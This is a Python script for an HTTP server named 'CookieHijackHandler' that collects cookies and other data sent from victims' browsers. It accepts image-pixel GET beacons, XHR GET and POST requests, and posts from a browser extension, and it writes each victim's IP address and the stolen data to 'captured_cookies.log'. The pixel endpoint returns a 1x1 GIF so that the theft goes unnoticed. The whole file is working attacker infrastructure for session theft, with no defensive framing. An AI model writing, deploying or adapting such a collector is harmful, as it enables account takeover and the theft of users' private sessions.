import http.server
import socketserver
import urllib.parse
import datetime
import json

PORT = 8080

class CookieHijackHandler(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        parsed_path = urllib.parse.urlparse(self.path)
        query_params = urllib.parse.parse_qs(parsed_path.query)

        if 'data' in query_params:
            exfiltrated_data = query_params['data'][0]
            timestamp = datetime.datetime.now().isoformat()
            client_ip = self.client_address[0]

            print(f"[{timestamp}] Incoming Beacon from {client_ip}:")
            print(f"    Raw Path: {self.path}")
            print(f"    Exfiltrated Data: {urllib.parse.unquote(exfiltrated_data)}")

            with open("captured_cookies.log", "a") as f:
                f.write(f"[{timestamp}] From IP: {client_ip} | Data: {urllib.parse.unquote(exfiltrated_data)}\n")

            self.send_response(200)
            self.send_header("Content-type", "image/gif")
            self.send_header("Content-Length", "43")
            self.end_headers()
            self.wfile.write(
                b"\x47\x49\x46\x38\x39\x61\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff\x00\x00\x00\x2c\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02\x4c\x01\x00\x3b"
            )
        elif 'cookieData' in query_params:
            exfiltrated_data = query_params['cookieData'][0]
            timestamp = datetime.datetime.now().isoformat()
            client_ip = self.client_address[0]
            print(f"[{timestamp}] XHR GET Beacon from {client_ip}:")
            print(f"    Exfiltrated Cookie Data: {urllib.parse.unquote(exfiltrated_data)}")
            with open("captured_cookies.log", "a") as f:
                f.write(f"[{timestamp}] From IP: {client_ip} | XHR GET Data: {urllib.parse.unquote(exfiltrated_data)}\n")
            self.send_response(200)
            self.end_headers()
        else:
            super().do_GET()

    def do_POST(self):
        parsed_path = urllib.parse.urlparse(self.path)
        if parsed_path.path == '/xhr_log':
            content_length = int(self.headers['Content-Length'])
            post_data = self.rfile.read(content_length).decode('utf-8')
            parsed_post_data = urllib.parse.parse_qs(post_data)
            timestamp = datetime.datetime.now().isoformat()
            client_ip = self.client_address[0]
            print(f"[{timestamp}] XHR POST Beacon from {client_ip}:")
            print(f"    Raw POST Data: {post_data}")
            if 'cookieData' in parsed_post_data:
                print(f"    Exfiltrated Cookie Data: {urllib.parse.unquote(parsed_post_data['cookieData'][0])}")
            with open("captured_cookies.log", "a") as f:
                f.write(f"[{timestamp}] From IP: {client_ip} | XHR POST Data: {post_data}\n")
            self.send_response(200)
            self.end_headers()
        elif parsed_path.path == '/extension_log':
            content_length = int(self.headers['Content-Length'])
            post_data = self.rfile.read(content_length).decode('utf-8')
            parsed_json = json.loads(post_data)
            timestamp = datetime.datetime.now().isoformat()
            client_ip = self.client_address[0]
            print(f"[{timestamp}] Extension POST Log from {client_ip}:")
            print(f"    Source: {parsed_json.get('source', 'unknown')}")
            print(f"    Data: {parsed_json.get('data', 'no data')}")
            with open("captured_cookies.log", "a") as f:
                f.write(f"[{timestamp}] From IP: {client_ip} | Extension Log - Source: {parsed_json.get('source', 'unknown')} | Data: {parsed_json.get('data', 'no data')}\n")
            self.send_response(200)
            self.end_headers()
        else:
            super().do_POST()

with socketserver.TCPServer(("", PORT), CookieHijackHandler) as httpd:
    print(f"Serving the echo chamber at port {PORT}")
    httpd.serve_forever()